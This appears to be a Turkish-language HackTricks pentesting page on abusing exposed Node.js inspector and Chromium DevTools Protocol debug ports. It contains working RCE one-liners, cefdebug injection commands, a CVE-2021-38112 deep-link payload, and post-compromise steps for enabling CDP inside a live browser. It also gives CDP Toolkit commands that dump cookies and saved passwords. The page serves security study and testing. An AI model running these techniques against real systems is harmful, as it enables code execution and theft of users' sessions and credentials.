# <span class="translation-source-anchor" id="node-inspectorcef-debug-abuse"></span>Node inspector/CEF hata ayıklama istismarları

{{#include ../../banners/hacktricks-training.md}}

Geçmişteki pratik örnekler arasında Multimaster uygulamalı anlatımı ve CVE-2019-1414 Visual Studio Code hata ayıklayıcısı saldırısı yer alır; bunları sürüme özgü bağlam olarak değerlendirin, güncel her Electron veya Chromium hedefinin aynı temel özellikleri sunduğunu varsaymayın.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="basic-information"></span>Temel Bilgiler

[Belgelerden](https://nodejs.org/learn/getting-started/debugging): `--inspect` anahtarıyla başlatıldığında, bir Node.js süreci bir hata ayıklama istemcisini dinler. **Varsayılan olarak**, **`127.0.0.1:9229`** ana bilgisayarında ve bağlantı noktasında dinler. Her sürece ayrıca **benzersiz** bir **UUID** atanır.<sup>[[4]](#references)</sup>

Denetçi istemcilerinin bağlanabilmesi için ana bilgisayar adresini, bağlantı noktasını ve UUID'yi bilmesi ve belirtmesi gerekir. Tam bir URL şu biçimde görünür: `ws://127.0.0.1:9229/0f2c936f-b1cd-4ac9-aab3-f63b0f33d55e`.<sup>[[4]](#references)</sup>

> [!WARNING]
> **Hata ayıklayıcı Node.js yürütme ortamına tam erişime sahip** olduğundan, bu bağlantı noktasına bağlanabilen kötü niyetli bir kişi Node.js süreci adına rastgele kod çalıştırabilir (**olası ayrıcalık yükseltme**).<sup>[[4]](#references)</sup>

Denetçiyi başlatmanın birkaç yolu vardır:<sup>[[4]](#references)</sup>

```bash
node --inspect app.js #Will run the inspector in port 9229
node --inspect=4444 app.js #Will run the inspector in port 4444
node --inspect=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
node --inspect-brk=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
# --inspect-brk also pauses at the start of the user script

node --inspect --inspect-port=0 app.js #Will run the inspector in a random port
# Note that using "--inspect-port" without "--inspect" or "--inspect-brk" won't run the inspector
```

Denetlenen bir süreci başlattığınızda şöyle bir şey görünür:<sup>[[4]](#references)</sup>

```
Debugger ending on ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
For help, see: https://nodejs.org/en/docs/inspector
```

**CEF** (**Chromium Embedded Framework**) tabanlı süreçler, `--remote-debugging-port=9222` ile bir hata ayıklayıcıyı kullanıma açabilir. Bu, tarayıcıyı Node.js denetçisi yerine [**Chrome DevTools Protokolü**](https://chromedevtools.github.io/devtools-protocol/) üzerinden kullanıma açar; dolayısıyla Node.js `process` tabanlı yükler varsayılan olarak doğrudan uygulanamaz.<sup>[[2]](#references)[[5]](#references)</sup>

Hata ayıklaması etkin bir tarayıcıyı başlattığınızda şöyle bir şey görünür:<sup>[[2]](#references)[[5]](#references)</sup>

```
DevTools listening on ws://127.0.0.1:9222/devtools/browser/7d7aa9d9-7c61-4114-b4c6-fcf5c35b4369
```

### <span class="translation-source-anchor" id="enumerating-and-driving-a-cdp-endpoint"></span>CDP uç noktasını keşfetme ve kontrol etme

HTTP keşif uç noktaları, **tarayıcı** WebSocket'ini tek tek **hedeflerin** (sekme, işçi, uzantı vb.) WebSocket'lerinden ayırır. Tarayıcı uç noktası için `/json/version`, hedefler için `/json/list` sorgulanır; döndürülen `webSocketDebuggerUrl` değerleri, CDP'nin JSON-RPC benzeri mesajlarıyla doğrudan kontrol edilebilir.<sup>[[5]](#references)</sup>

```bash
# Browser metadata and browser-level WebSocket
curl -s http://127.0.0.1:9222/json/version | jq

# Pages/workers and their target-level WebSockets
curl -s http://127.0.0.1:9222/json/list |
  jq '.[] | {id, type, title, url, webSocketDebuggerUrl}'

BROWSER_WS=$(curl -s http://127.0.0.1:9222/json/version | jq -r .webSocketDebuggerUrl)
PAGE_WS=$(curl -s http://127.0.0.1:9222/json/list | jq -r '[.[] | select(.type=="page")][0].webSocketDebuggerUrl')
```

Örneğin, `websocat "$BROWSER_WS"` ile bağlanıp `{"id":1,"method":"Target.getTargets"}` veya `{"id":2,"method":"Storage.getCookies"}` gönderin. Bir sayfa hedefinde (`websocat "$PAGE_WS"`), `Runtime.evaluate` ilgili oluşturucuda çalışır ve `Page.captureScreenshot` base64 kodlamalı bir ekran görüntüsü döndürür. `document.cookie`, `HttpOnly` çerezlerini gösteremez; oysa `Storage.getCookies` tarayıcıdan çerez deposunu ister.<sup>[[5]](#references)</sup>

```json
{"id":3,"method":"Runtime.evaluate","params":{"expression":"({url:location.href,title:document.title,cookie:document.cookie})","returnByValue":true}}
{"id":4,"method":"Page.captureScreenshot","params":{"format":"png"}}
```

### Tarayıcılar, WebSocket'ler ve aynı kaynak ilkesi <a href="#browsers-websockets-and-same-origin-policy" id="browsers-websockets-and-same-origin-policy"></a>

Bir web tarayıcısında açılan web siteleri, tarayıcı güvenlik modeli kapsamında WebSocket ve HTTP istekleri gönderebilir. **İlk bir HTTP bağlantısı** , **benzersiz bir hata ayıklama oturumu kimliği edinmek** için gereklidir. **Aynı kaynak ilkesi** , web sitelerinin **bu HTTP bağlantısını** kurmasını **engeller** . Ek güvenlik için [**DNS yeniden bağlama saldırılarına**](https://en.wikipedia.org/wiki/DNS_rebinding)**,** Node.js, bağlantıdaki **'Host' başlıklarının** ya bir **IP adresi** belirtmesini ya da tam olarak **`localhost`** belirtmesini doğrular.<sup>[[4]](#references)</sup>

> [!TIP]
> Bu **güvenlik önlemi, denetleyicinin** **yalnızca bir HTTP isteği göndererek** istismar edilip kod çalıştırılmasını önler (bu, bir SSRF güvenlik açığı istismar edilerek yapılabilir).<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="starting-inspector-in-running-processes"></span>Çalışan süreçlerde denetleyiciyi başlatma

Çalışan bir Node.js sürecine **SIGUSR1 sinyali** göndererek varsayılan bağlantı noktasında **denetleyiciyi başlatmasını** sağlayabilirsiniz. Ancak yeterli ayrıcalıklara sahip olmanız gerektiğini unutmayın; bu, size **süreç içindeki bilgilere ayrıcalıklı erişim** sağlayabilir ama doğrudan bir ayrıcalık yükseltmesi sağlamaz.<sup>[[4]](#references)</sup>

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```

> [!TIP]
> Bu, kapsayıcılarda kullanışlıdır; çünkü `--inspect` ile **süreci kapatıp yenisini başlatmak** **bir seçenek değildir** ; zira **kapsayıcı** süreçle birlikte **sonlandırılır** .<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="connect-to-inspectordebugger"></span>Denetleyici/hata ayıklayıcıya bağlanma

**Chromium tabanlı bir tarayıcıya** bağlanmak için Chrome veya Edge'de sırasıyla `chrome://inspect` ya da `edge://inspect` URL'lerine erişebilirsiniz. Configure düğmesine tıklayarak **hedef ana bilgisayarın ve bağlantı noktasının** doğru şekilde listelendiğinden emin olun. Görselde bir Uzaktan Kod Yürütme (RCE) örneği gösteriliyor:<sup>[[2]](#references)[[4]](#references)</sup>

![Ardından hata ayıklayıcıya erişmek için bir URL görünür. Örn. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d - Denetleyici/hata ayıklayıcıya bağlanma: Chromium tabanlı bir tarayıcıya bağlanmak için,...](<../../images/image (674).png>)

**Komut satırını** kullanarak bir hata ayıklayıcıya/denetleyiciye şu şekilde bağlanabilirsiniz:<sup>[[2]](#references)[[4]](#references)</sup>

```bash
node inspect <ip>:<port>
node inspect 127.0.0.1:9229
# RCE example from debug console
debug> exec("process.mainModule.require('child_process').exec('/Applications/iTerm.app/Contents/MacOS/iTerm2')")
```

[**https://github.com/taviso/cefdebug**](https://github.com/taviso/cefdebug) aracı, yerel olarak çalışan denetleyicileri **bulmayı** ve bunlara **kod enjekte etmeyi** sağlar.<sup>[[2]](#references)</sup>

```bash
#List possible vulnerable sockets
./cefdebug.exe
#Check if possibly vulnerable
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.version"
#Exploit it
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.mainModule.require('child_process').exec('calc')"
```

> [!TIP]
> Bir tarayıcıya [**Chrome DevTools Protocol**](https://chromedevtools.github.io/devtools-protocol/) üzerinden bağlanıldığında **NodeJS RCE istismarlarının işe yaramayacağını** unutmayın (bu protokolle yapılabilecek ilgi çekici şeyleri bulmak için API'yi incelemeniz gerekir).<sup>[[2]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="rce-in-nodejs-debuggerinspector"></span>Node.js Hata Ayıklayıcısı/Denetleyicisinde RCE

> [!TIP]
> Electron'da bir XSS'den nasıl [**RCE elde edileceğini**](../../desktop-application-security/electron-desktop-apps/index.html) öğrenmek için buraya geldiyseniz lütfen bu sayfaya bakın.

Bir Node **denetleyicisine** **bağlanabildiğinizde** **RCE** elde etmenin yaygın yollarından bazıları şunlardır (görünüşe göre bu yöntem **Chrome DevTools Protocol bağlantısında işe yaramaz**):<sup>[[2]](#references)</sup>

```javascript
process.mainModule.require("child_process").exec("calc")
window.appshell.app.openURLInDefaultBrowser("c:/windows/system32/calc.exe")
require("child_process").spawnSync("calc.exe")
Browser.open(JSON.stringify({ url: "c:\\windows\\system32\\calc.exe" }))
```

## <span class="translation-source-anchor" id="chrome-devtools-protocol-payloads"></span>Chrome DevTools Protocol yükleri

API'yi burada inceleyebilirsiniz: [https://chromedevtools.github.io/devtools-protocol/](https://chromedevtools.github.io/devtools-protocol/).<sup>[[5]](#references)</sup>
Bu bölümde, insanların bu protokolü istismar etmek için kullandığını gördüğüm ilgi çekici yöntemleri sıralayacağım.

### <span class="translation-source-anchor" id="chrome-136-default-profile-restriction"></span>Chrome 136 ve sonraki sürümlerde varsayılan profil kısıtlaması

**Chrome 136** sürümünden itibaren Chrome, **varsayılan Chrome veri dizinini** hedeflediklerinde `--remote-debugging-port` ve `--remote-debugging-pipe` seçeneklerini yok sayar. Bu seçeneğin, kullanıcının normal ve kimliği doğrulanmış profilini basit bayrak tabanlı tekniğin açığa çıkarmasını önleyen ayrı şifreleme anahtarı ve yalıtılmış tarayıcı durumu nedeniyle, standart olmayan bir `--user-data-dir` ile birlikte kullanılması gerekir. Bu Chrome'a özgü kısıtlamanın, doğrulama yapılmadan eski Chrome sürümlerini, Chrome for Testing'i, Electron/CEF uygulamalarını veya diğer Chromium türevlerini kapsadığı varsayılmamalıdır.<sup>[[14]](#references)</sup>

```bash
# Valid current-Chrome debugging setup, but this is a new isolated profile
google-chrome --remote-debugging-port=9222 --user-data-dir=/tmp/chrome-cdp-lab
```

Bu nedenle, yalnızca `--remote-debugging-port` ile başlatılmış çalışan bir Chrome süreci görmek, CDP'nin etkinleştiğini **kanıtlamaz** . Dinleyiciyi ve `/json/version` uç noktasını doğrulayın ve bunun hangi profil tarafından kullanıldığını belirleyin.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="parameter-injection-via-deep-links"></span>Derin Bağlantılar Üzerinden Parametre Enjeksiyonu

[**CVE-2021-38112**](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/) vakasında Rhino Security, CEF tabanlı bir uygulamanın sistemde özel bir URI **kaydettiğini** (workspaces://index.html) tam URI'yi aldığını ve ardından bu URI'den kısmen oluşturulan bir yapılandırmayla CEF tabanlı uygulamayı **başlattığını** ortaya çıkardı.<sup>[[8]](#references)</sup>

URI parametrelerinin URL kodlamasının çözüldüğü ve CEF tabanlı uygulamayı başlatmak için kullanıldığı keşfedildi; bu da kullanıcının **komut satırına** **`--gpu-launcher`** bayrağını **enjekte etmesine** ve rastgele işlemler gerçekleştirmesine olanak tanıyordu.<sup>[[8]](#references)</sup>

Örneğin, şu yük:

```
workspaces://anything%20--gpu-launcher=%22calc.exe%22@REGISTRATION_CODE
```

calc.exe'yi çalıştırır.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-files"></span>Dosyaların Üzerine Yazma

**İndirilen dosyaların kaydedileceği** klasörü değiştirin ve uygulamanın sık kullanılan **kaynak kodunun** üzerine **yazacak** kendi **kötü amaçlı kodunuzu** içeren bir dosya indirin.<sup>[[5]](#references)[[6]](#references)</sup>

```javascript
ws = new WebSocket(url) //URL of the chrome devtools service
ws.send(
  JSON.stringify({
    id: 42069,
    method: "Browser.setDownloadBehavior",
    params: {
      behavior: "allow",
      downloadPath: "/code/",
    },
  })
)
```

### <span class="translation-source-anchor" id="webdriver-rce-and-exfiltration"></span>WebDriver ile RCE ve Veri Sızdırma

STAR Labs, WebDriver/CDP hizmetlerinin dışarıya açık olmasının rastgele dosyaların okunmasına ve RCE'ye olanak sağlayabileceğini gösterdi; bazı yapılandırmalarda DNS yeniden bağlama saldırısı, istismar zincirini tamamlayabilir.<sup>[[9]](#references)</sup>

ChromeDriver'ın WebDriver hizmeti, Chrome DevTools/CDP'den farklıdır. [`goog:chromeOptions.binary` özelliği](https://developer.chrome.com/docs/chromedriver/capabilities), yeni bir oturum için başlatılacak tarayıcı yürütülebilir dosyasını seçer. Yetkisiz bir kullanıcı kök olarak çalışan bir ChromeDriver hizmetine erişip kendi belirlediği yürütülebilir dosya yolunu içeren bir oturum isteği gönderebiliyorsa, bu başlatma hizmetin ayrıcalık sınırını aşabilir. Boş bir `/sessions` yanıtı, yeni oturumların oluşturulup oluşturulamayacağı sorusunu yanıtlamaz. Bu yolu kullanmanın mümkün olduğu sonucuna varmadan önce sürecin sahibini, dinleyiciye gerçekten erişilip erişilemediğini, oturum yetkilendirmesini, yürütülebilir dosyaya erişimi ve kısıtlamaları inceleyin; yalnızca süreç adı ya da yaygın bir bağlantı noktası yeterli değildir. [Google'ın güvenlik yönergeleri](https://developer.chrome.com/docs/chromedriver/security-considerations), ChromeDriver'ın ayrıcalıksız bir hesap altında çalıştırılmasını önerir. Pasif keşif, WebDriver oturumu oluşturmamalıdır.

Tarayıcı otomasyonu ve Chromium güvenliğiyle ilgili geçmiş vakalar için Counter WebDriver yazısını ve Project Zero'nun 773, 1742 ve 1944 numaralı sorunlarını inceleyin.<sup>[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)</sup>

### <span class="translation-source-anchor" id="enabling-cdp-inside-a-live-chromium-process"></span>Çalışan Bir Chromium Sürecinde CDP'yi Etkinleştirme

Chrome'un varsayılan profil kısıtlaması yalnızca komut satırı üzerinden etkinleştirme yolunu engeller. Tarayıcı sürecini değiştirmek için aynı kullanıcı düzeyinde yeterli erişim varsa, orijinal [**CDP-Enabler**](https://github.com/deathflamingo/CDP-Enabler) ve Cobalt Strike [**CDP-Enable-BOF**](https://github.com/kingofthenops/CDP-Enable-BOF), Chromium'un dışa aktarılmayan `content::DevToolsAgentHost::StartRemoteDebuggingServer` işlevini zaten çalışan `chrome.exe` veya `msedge.exe` sürecinin içinde çağırır. Dolayısıyla uç nokta, sekmelerini, uzantılarını, çerezlerini ve kimliği doğrulanmış durumunu koruyarak gerçek profile aittir.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

Sıradan x64 Chrome/Edge süreçlerinde BOF, tarayıcı penceresini ve yüklenmiş `chrome.dll`/`msedge.dll` dosyasını bulur, uzak PE'yi maskelenmiş imzalar için tarar, saplamalar ve bir bağlam bloğu ayırır, pencere yordamını geçici olarak değiştirir, ve son çağrıyı tarayıcının **UI iş parçacığında** gönderir. İlgili çalışma zamanı girdileri `StartRemoteDebuggingServer`, Chromium'un `operator new` işlecidir, `TCPServerSocketFactory::CreateForHttpServer` ve fabrika vtablosudur. Zorunlu imzaların her biri için benzersiz bir eşleşme bulunmadıkça yürütme durur.<sup>[[15]](#references)[[16]](#references)</sup>

BOF bir tarayıcı modu ve isteğe bağlı bir bağlantı noktası kabul eder. Ardından yardımcı betiği uç noktayı doğrulayabilir ve çerezleri toplayabilir; `chrome-iso`, Chrome'un Windows Process Isolation sınırı için ayrı bir yoldur.<sup>[[16]](#references)</sup>

```text
cdp-enable chrome
cdp-enable edge 9301
cdp-enable chrome-iso
python .\grab_cookies.py --port 9222 --output cookies.json
```

`chrome-iso` yolu, yalıtılmış sürece yönelik yalnızca sorgu izinli tanıtıcıları kullanır. Canlı sürecin PE görüntü boyutuyla eşleşen, yüklü `chrome.dll` dosyasını belirler, sembolleri bu yerel görüntüden çözümler, ve UI iş parçacığına ulaşmak için Chromium'un `WindowImpl` gönderimini, eşzamanlı `WM_COPYDATA` ile mevcut görüntüdeki bir User32 kancasını kullanır.<sup>[[16]](#references)</sup>

> [!WARNING]
> Bu, **ihlalin ardından tarayıcı sürecini değiştirme** tekniğidir; kimlik doğrulaması gerektirmeyen bir ağ atlatma yöntemi değildir. İlgili C++ sembolleri dışa aktarılmadığından ve tarayıcı güncellemelerinden sonra değişebildiğinden, tekniğin çalışması derlemeye bağlıdır.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="refreshing-signatures-after-browser-updates"></span>Tarayıcı güncellemelerinden sonra imzaları yenileme

Hedefte yüklü olan `chrome.dll` veya `msedge.dll` dosyasının tam sürümünü ve buna karşılık gelen PDB'yi kullanın. Windows SDK'daki `symchk.exe` sembolleri indirir; ardından depo betikleri `StartRemoteDebuggingServer` işlevini bulur, ayırıcı/soket fabrikası girdilerini türetir veya BOF içine gömülü her imzayı doğrular.<sup>[[16]](#references)[[18]](#references)</sup>

```powershell
# Run from a directory containing the exact target DLL
& 'C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\symchk.exe' /v chrome.dll /s 'srv*C:\symbols*https://chromium-browser-symsrv.commondatastorage.googleapis.com'
symchk /v /ocx edge-symchk.txt /s 'SRV*C:\symbols*https://msdl.microsoft.com/download/symbols' .\msedge.dll

python .\find_start_server.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll --validate-bof-signatures
```

Sıfır ya da birden fazla eşleşme sonucu keyfî bir adresle değiştirilmemelidir. Bilinen bir `operator new` veya `CreateForHttpServer` örüntüsü yeni bir maske oluşturamayacak kadar değiştiyse, bu sembolü incelemek ve hedef modülde benzersiz olan bir bayt dizisi türetmek için PDB ile `pe_signature_finder.py` kullanın.<sup>[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="authenticated-browser-extraction-with-cdp-toolkit"></span>CDP Toolkit ile kimliği doğrulanmış tarayıcıdan veri çıkarma

Bu teknik, App-Bound Encryption'ı (ABE) çevrimdışı olarak çözmez veya cihaza bağlamayı kaldırmaz. Bunun yerine, meşru tarayıcıyı bir **şifre çözme oracle'ı ve kimliği doğrulanmış etkileşim vekili** olarak kullanır: `Storage.getCookies` canlı tarayıcıdan çerez deposunu isterken, gezinme/ekran kaydı iş akışları istekleri, depolamayı, kurumsal kimlik doğrulamayı ve cihaza bağlı davranışları kurbanın mevcut tarayıcısında tutar.<sup>[[17]](#references)[[18]](#references)</sup>

Operatörün sıçrama noktası üzerinden döngü geri CDP dinleyicisine yönlendirme yaptıktan sonra, [**CDP Toolkit**](https://github.com/kingofthenops/CDP-toolkit) yaygın bulguları listeleyip toplayabilir.<sup>[[17]](#references)[[18]](#references)</sup>

```powershell
pip install -e .
cdptk discover --cdp-endpoint http://127.0.0.1:9222
cdptk tabs list --cdp-endpoint http://127.0.0.1:9222
cdptk cookies dump --cdp-endpoint http://127.0.0.1:9222 --out cookies.json
cdptk tabs screenshot 1 --cdp-endpoint http://127.0.0.1:9222 --out tab.png
cdptk history search azure --cdp-endpoint http://127.0.0.1:9222 --limit 50
cdptk bookmarks list --cdp-endpoint http://127.0.0.1:9222 --out bookmarks.json
cdptk saved-passwords list --cdp-endpoint http://127.0.0.1:9222
cdptk extensions list --cdp-endpoint http://127.0.0.1:9222
```

`discover`, `tabs list`, `cookies dump` ve `tabs screenshot` çoğunlukla `/json/version`, hedef listesi, `Storage.getCookies` ve `Page.captureScreenshot` için sarmalayıcılardır. Geçmiş, yer işaretleri, uzantılar ve parola üst verileri içinse geçici bir `chrome://`/`edge://` WebUI hedefi gerekir: araç takımı yüzeyin oluşturulmasını bekler, modelini veya DOM'unu inceler, sonucu toplar, ve hedefi kapatır.<sup>[[17]](#references)[[18]](#references)</sup>

`saved-passwords dump` daha ileri gider: kayıtlı oturum açma bilgilerinin gerçek kaynağını açar, bir kimlik bilgisi alanına odaklanır, CDP giriş olaylarıyla yerel otomatik doldurma önerisini seçer ve doldurulmuş değerleri okur. Kaynak/bağlantı noktası/yol, kaydedilmiş parola alanıyla yakından eşleşmelidir; öneri açılır penceresi tarayıcının yerel kullanıcı arayüzü olduğundan görünür mod güvenilir varsayılandır.<sup>[[17]](#references)[[18]](#references)</sup>

Canlı etkileşim için `browser-takeover screencast`, kareleri aktarır ve gerçek bir hedefe girdi gönderir (arka plan veya ekran dışı modlar dâhil). `browser-takeover proxy` ise HTTP ve HTTPS `CONNECT` bağlantılarını yerel olarak kabul eder ve gizli Chrome hedefleri üzerinden üst sunucuya istek gönderir, gizli hedeflerin kullanılamadığı durumlarda arka plan sekmelerine geçiş yapar; bu, kurbanın ağ/kimlik doğrulama bağlamını korur ancak döndürülen içeriği operatörün tarayıcısı işlediğinden karmaşık istemci tarafı uygulamalarında daha az aslına sadıktır.<sup>[[17]](#references)[[18]](#references)</sup>

Tespit için yalnızca `--remote-debugging-*` komut satırı telemetrisine güvenmeyin: tarayıcı süreçlerine yönelik olağan dışı tanıtıcıları ve bellek işlemlerini (`PROCESS_VM_OPERATION`, `PROCESS_VM_WRITE`, iş parçacığı oluşturma), DLL enjeksiyonunu ve Chrome/Edge'e ait beklenmedik geri döngü dinleme soketlerini de ilişkilendirin.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>İstismar Sonrası

Gerçek bir ortamda, Chromium tabanlı bir tarayıcı kullanan kullanıcının bilgisayarını **ele geçirdikten sonra** , geçmişte başvurulan bir teknik tarayıcıyı hata ayıklama etkin olarak yeniden başlatmak ve geri döngü bağlantı noktasını yönlendirmekti. Bu, seçilen profili hâlâ kabul eden ürünlerde/sürümlerde kurbanın tarama durumunu açığa çıkarabilir; ancak Chrome 136 ve üzeri sürümlerde bu yöntem varsayılan veri dizinine karşı çalışmaz.<sup>[[7]](#references)[[14]](#references)</sup>

Özgün yeniden başlatma komutu, eski/sürüme özgü hedefler için aşağıda korunmuştur. İkinci komut, güncel Chrome'da desteklenen biçimdir; ancak kurbanın normal kimliği doğrulanmış durumunu yeniden açmak yerine yalıtılmış bir profil oluşturur.<sup>[[7]](#references)[[14]](#references)</sup>

```powershell
# Historical: verify whether the target actually honors it
Start-Process "Chrome" "--remote-debugging-port=9222 --restore-last-session"

# Current Chrome: CDP works, but against a new profile
Start-Process "Chrome" "--remote-debugging-port=9222 --user-data-dir=$env:TEMP\chrome-cdp"
```

macOS'a özgü Chromium'u yeniden başlatma, uzantı ve CDP teknikleri için [macOS Chromium Injection](../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-chromium-injection.md) sayfasına bakın.



## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [HackTheBox - Çoklu Usta (IppSec)](https://www.youtube.com/watch?v=iwR746pfTEc&t=6345s)
- [2] [taviso/cefdebug - CEF/Chromium hata ayıklayıcı inceleme ve istismar aracı](https://github.com/taviso/cefdebug)
- [3] [CVE-2019-1414: Chrome DevTools Hata Ayıklayıcısı Üzerinden Visual Studio Code'da Uzaktan Kod Yürütme](https://iwantmore.pizza/posts/cve-2019-1414.html)
- [4] [Node.js Hata Ayıklama Kılavuzu - Başlarken](https://nodejs.org/learn/getting-started/debugging)
- [5] [Chrome DevTools Protokolü](https://chromedevtools.github.io/devtools-protocol/)
- [6] [corCTF 2021 Yazısı - saasme (Larry Yuan)](https://larry.science/post/corctf-2021/#saasme-2-solves)
- [7] [Sömürü Sonrası: Tarama Oturumlarını Uzaktan Gözlemlemek ve Denetlemek için Chrome'un Hata Ayıklama Özelliğinden Yararlanma](https://embracethered.com/blog/posts/2020/chrome-spy-remote-control/)
- [8] [CVE-2021-38112: AWS WorkSpaces'te Uzaktan Kod Yürütme](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/)
- [9] [Benimle mi Konuşuyorsun? - DNS Yeniden Bağlama ve CDP ile WebDriver Üzerinden Uzaktan Kod Yürütme (STAR Labs)](https://starlabs.sg/blog/2021/04-you-talking-to-me/)
- [10] [WebDriver'ı Karşıla - Botluktan Uzaktan Kod Yürütmeye](https://medium.com/@knownsec404team/counter-webdriver-from-bot-to-rce-b5bfb309d148)
- [11] [Google Project Zero Sorunu 773 (Chromium hata izleyicisi)](https://bugs.chromium.org/p/project-zero/issues/detail?id=773)
- [12] [Google Project Zero Sorunu 1742 (Chromium hata izleyicisi)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1742)
- [13] [Google Project Zero Sorunu 1944 (Chromium hata izleyicisi)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1944)
- [14] [Güvenliği artırmak için uzaktan hata ayıklama anahtarlarında yapılan değişiklikler - Chrome for Developers](https://developer.chrome.com/blog/remote-debugging-port)
- [15] [Çalışan bir Edge tarayıcısına CDP enjekte etmek: Çalışma zamanı tarayıcı araçlandırmasına derinlemesine bakış](https://deathflamingo.com/blog/cdp_enabler/)
- [16] [kingofthenops/CDP-Enable-BOF](https://github.com/kingofthenops/CDP-Enable-BOF)
- [17] [kingofthenops/CDP-toolkit](https://github.com/kingofthenops/CDP-toolkit)
- [18] [SpecterOps - Kurabiye Canavarı'nın dönüşü](https://specterops.io/blog/2026/08/13/chrome-devtools-protocol-cookie-theft/)
{{#include ../../banners/hacktricks-training.md}}
